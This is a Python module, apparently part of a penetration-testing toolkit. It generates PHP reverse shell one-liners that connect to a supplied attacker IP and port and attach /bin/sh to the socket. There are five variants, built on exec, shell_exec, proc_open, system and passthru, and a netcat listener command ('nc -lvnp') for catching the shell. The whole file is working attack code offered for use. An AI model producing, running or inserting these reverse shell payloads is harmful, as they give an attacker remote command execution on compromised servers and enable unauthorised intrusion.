"""
PHP reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate PHP reverse shell payloads using various execution functions.

    Covers: exec(), shell_exec(), system(), passthru(), and proc_open().

    Each variant uses fsockopen() to establish the TCP connection and a
    different PHP function to execute /bin/sh with the socket as I/O.

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "php_exec": (
            f"php -r '$sock=fsockopen(\"{ip}\",{port});"
            f"exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "php_shell_exec": (
            f"php -r '$sock=fsockopen(\"{ip}\",{port});"
            f"shell_exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "php_socket": (
            f"php -r "
            f"'$s=fsockopen(\"{ip}\",{port});"
            f"$proc=proc_open(\"/bin/sh -i\","
            f"array(0=>$s,1=>$s,2=>$s),$pipes);'"
        ),
        "php_system": (
            f"php -r "
            f"'$s=fsockopen(\"{ip}\",{port});"
            f"system(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "php_passthru": (
            f"php -r "
            f"'$s=fsockopen(\"{ip}\",{port});"
            f"passthru(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
    }


def get_listener() -> str:
    """Get the listener command for PHP shells."""
    return "nc -lvnp {port}"